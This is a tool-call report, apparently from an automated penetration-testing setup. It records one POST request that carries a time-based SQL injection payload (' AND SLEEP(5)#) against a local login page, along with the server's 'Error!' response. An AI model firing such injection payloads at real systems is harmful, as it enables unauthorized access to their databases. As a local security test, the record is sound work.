# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: login_time_based_confirm_sqli
- **Call ID**: 3JWs79rJAUEsRQ6fvs1POKOwAKM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: username=admin&password=%27%20AND%20SLEEP(5)%23
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8080/login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/login.php)
[info] request packet (295 bytes):
POST /login.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

username=admin&password=%27%20AND%20SLEEP(5)%23
[info] remote 127.0.0.1:8080 is open
[info] dns: 93ns, connect: 118.283µs, server: 3.635719ms, total: 4.0558ms
[info] response: HTTP/1.1 200 OK (body size: 536)
[info] request packet [size:295] saved to /home/djx/yakit-projects/temp/http-request-2134923357.txt
[info] response packet [size:908] saved to /home/djx/yakit-projects/temp/http-response-508766417.txt
[info] response packet (908 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:19:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Set-Cookie: PHPSESSID=affe763354ce8b29b21d18ef8216c49f; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 536

Error! 
<!-- The login form --> 
<form action="login.php" method="POST">
    <div class="form-group">
        <label for="user">Username:</label>
        <input type="text" class="form-control" id="username" name="username" required>
    </div>
    <div class="form-group">
        <label for="pwd">Password:</label>
        <input type="password" class="form-control" id="password" name="password" required>
    </div>
    <button type="submit" class="btn btn-default">Login</button>
</form>

<a href="/index.php">Back to index</a><br>
``````````

## STDERR

(empty)
